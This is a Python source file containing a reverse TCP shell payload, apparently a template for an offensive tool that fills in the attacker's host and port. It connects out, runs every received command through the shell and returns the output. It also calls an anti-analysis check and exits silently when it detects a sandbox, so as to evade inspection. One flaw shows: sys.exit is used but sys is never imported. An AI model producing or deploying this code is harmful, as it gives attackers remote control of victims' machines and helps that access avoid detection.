import socket
import subprocess
import os
from modules.anti_analysis import is_analysis_environment

def reverse_tcp_shell(host, port):
    if is_analysis_environment():
        # If analysis environment detected, exit silently or perform decoy actions
        sys.exit(0)

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((host, port))
        s.sendall(b"[*] Connection Established!\n")

        while True:
            command = s.recv(1024).decode().strip()
            if command.lower() == 'exit':
                break
            
            if command.lower() == 'cd':
                s.sendall(b"Please specify a directory to change to.\n")
                continue

            if command.lower().startswith('cd '):
                try:
                    os.chdir(command[3:].strip())
                    s.sendall(b"Changed directory to " + os.getcwd().encode() + b"\n")
                except FileNotFoundError:
                    s.sendall(b"Directory not found.\n")
                except Exception as e:
                    s.sendall(str(e).encode() + b"\n")
                continue

            try:
                proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, stdin=subprocess.PIPE)
                stdout_value = proc.stdout.read() + proc.stderr.read()
                s.sendall(stdout_value + b"\n")
            except Exception as e:
                s.sendall(str(e).encode() + b"\n")
    except Exception as e:
        pass
    finally:
        s.close()

if __name__ == "__main__":
    # These will be replaced by the tool with actual IP and Port
    LHOST = "127.0.0.1" 
    LPORT = 4444
    reverse_tcp_shell(LHOST, LPORT)
